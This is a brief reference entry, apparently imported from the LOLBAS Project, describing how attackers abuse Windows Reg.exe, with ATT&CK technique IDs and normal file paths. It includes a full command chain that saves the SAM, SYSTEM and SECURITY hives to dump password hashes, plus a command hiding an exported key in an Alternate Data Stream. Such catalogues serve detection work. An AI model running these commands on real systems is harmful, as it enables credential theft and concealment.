---
title: "Reg.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, credentials]
---
# Reg.exe

Used to manipulate the registry

## How attackers use it
- **ADS** (T1564.004): Export the target Registry key and save it to the specified .REG file within an Alternate data stream.
  `reg export HKLM\SOFTWARE\Microsoft\Evilreg {PATH_ABSOLUTE}:evilreg.reg`
- **Credentials** (T1003.002): Dump registry hives (SAM, SYSTEM, SECURITY) to retrieve password hashes and key material
  `reg save HKLM\SECURITY {PATH_ABSOLUTE:.1.bak} && reg save HKLM\SYSTEM {PATH_ABSOLUTE:.2.bak} && reg save HKLM\SAM {PATH_ABSOLUTE:.3.bak}`

## Normal locations
- `C:\Windows\System32\reg.exe`
- `C:\Windows\SysWOW64\reg.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
